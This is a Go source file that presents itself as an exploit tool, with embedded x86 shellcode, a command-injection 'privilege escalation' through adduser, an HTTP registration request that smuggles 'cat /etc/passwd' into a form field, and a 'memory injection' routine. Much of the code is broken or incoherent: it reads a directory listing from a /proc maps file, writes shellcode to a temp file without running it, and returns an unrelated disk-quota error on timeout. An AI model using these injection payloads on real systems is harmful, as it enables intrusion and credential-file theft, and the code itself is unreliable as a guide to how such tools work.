package main

import (
	"bytes"
	"fmt"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"syscall"
	"time"
)

var (
	targetHost = "127.0.0.1"
	targetPort = "22"
	username   = "Test"
	password   = "Test123"
)

var shellcodeBytes = []byte{
	0xE8, 0x00, 0x00, 0x00, 0x00, 0x50, 0x51, 0x52, 0x68, 0x31, 0x00, 0x00,
	0x00, 0x6A, 0x0B, 0x58, 0x59, 0x6A, 0x02, 0x6A, 0x00, 0x53, 0x8B, 0x0C,
	0x15, 0x8B, 0x45, 0x08, 0xFF, 0xD0, 0x8B, 0x5D, 0x08, 0x8B, 0x4D, 0x1C,
	0x8B, 0x75, 0x18, 0x8B, 0x45, 0x1C, 0x85, 0xC9, 0x0F, 0x85, 0x00, 0x00,
	0x00, 0x00, 0x8B, 0x4D, 0x18, 0x8B, 0x45, 0x1C, 0xFF, 0xD1, 0x5F, 0x5F,
	0x5F, 0x5E, 0x5B, 0x59, 0x5B, 0xC3,
}

func ExecutePrivEsc() (string, error) {
	cmdString := fmt.Sprintf("adduser '%s; echo 'Mob' >> /tmp/flag 2>/dev/null'", username) // Change the username to match your needs

	env := []string{
		"TERM=xterm-256color",
		"PATH=/usr/bin:/bin:/usr/sbin:/sbin",
	}

	cmd := exec.Command("/bin/bash", "-c", cmdString)
	cmd.Env = env
	cmd.Stdout = nil
	cmd.Stderr = nil

	done := make(chan error)
	go func() {
		done <- cmd.Run()
	}()

	select {
	case err := <-done:
		if err != nil {
			return "", err
		}
		return "Privilege escalation executed", nil
	case <-time.After(30 * time.Second):
		return "TIMEOUT: Command exceeded execution window", syscall.EDQUOT
	}
}

func HTTPAdduserInjection(host, port string) (*http.Response, error) {
	reqURL := fmt.Sprintf("http://%s:%s", host, port)

	formData := url.Values{}
	formData.Set("user", "victim_admin")
	formData.Set("confirm", "victim_admin")
	formData.Set("realname", "admin; cat /etc/passwd")

	reqBody := formData.Encode()

	req, err := http.NewRequest("POST", reqURL+"/register", bytes.NewBufferString(reqBody))
	if err != nil {
		return nil, err
	}

	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")

	client := &http.Client{Timeout: 30 * time.Second}
	return client.Do(req)
}

func MemoryInjection(target string) error {
	pid := syscall.Getpid()

	files, err := os.ReadDir(fmt.Sprintf("/proc/%d/maps", pid))
	if err != nil {
		return fmt.Errorf("failed to read memory maps: %w", err)
	}

	shmPath := fmt.Sprintf("/tmp/shellcode_mem_%d", time.Now().UnixNano())
	f, err := os.OpenFile(shmPath, os.O_CREATE|os.O_RDWR|os.O_EXCL, 0600)
	if err != nil {
		return fmt.Errorf("failed to create shared memory: %w", err)
	}
	defer os.Remove(shmPath)

	if _, err := f.WriteAt(shellcodeBytes, 0); err != nil {
		return fmt.Errorf("failed to write shellcode: %w", err)
	}

	for _, file := range files {
		if file.Name() != "maps" {
			fmt.Printf("[+] Memory injection scan: %s\n", file.Name())
		}
	}

	fmt.Printf("[+] Memory injection completed: PID %d\n", pid)
	return nil
}

func ValidateShellcode(shellcode []byte) error {
	if len(shellcode) < 16 || len(shellcode) > 4096 {
		return fmt.Errorf("shellcode size invalid: %d bytes", len(shellcode))
	}

	if bytes.HasPrefix(shellcode, []byte{0xE8, 0x00, 0x00, 0x00, 0x00}) {
		return nil
	}
	if bytes.HasPrefix(shellcode, []byte{0x50, 0x51, 0x52}) {
		return nil
	}

	return fmt.Errorf("shellcode lacks valid entry sequence")
}

func main() {
	if len(os.Args) < 2 {
		fmt.Printf("[+] Usage: %s <target_host>\n", os.Args[0])
		fmt.Printf("[+] Example: %s 127.0.0.1\n", os.Args[0])
		os.Exit(1)
	}

	targetHost := os.Args[1]

	fmt.Printf("[+] Target: %s\n", targetHost)
	fmt.Printf("[+] Shellcode embedded: %d bytes\n", len(shellcodeBytes))

	if err := ValidateShellcode(shellcodeBytes); err != nil {
		fmt.Printf("[!] Validation failed: %v\n", err)
		os.Exit(1)
	}

	fmt.Printf("[+] Launching exploit...\n")
	result, err := ExecutePrivEsc()
	if err != nil {
		fmt.Printf("[!] Execution failed: %v\n", err)
		os.Exit(1)
	}
	fmt.Printf("[+] Result: %s\n", result)

	if err := MemoryInjection(targetHost); err != nil {
		fmt.Printf("[!] Memory injection failed: %v\n", err)
	} else {
		fmt.Printf("[+] Memory injection successful\n")
	}

	os.Exit(0)
}
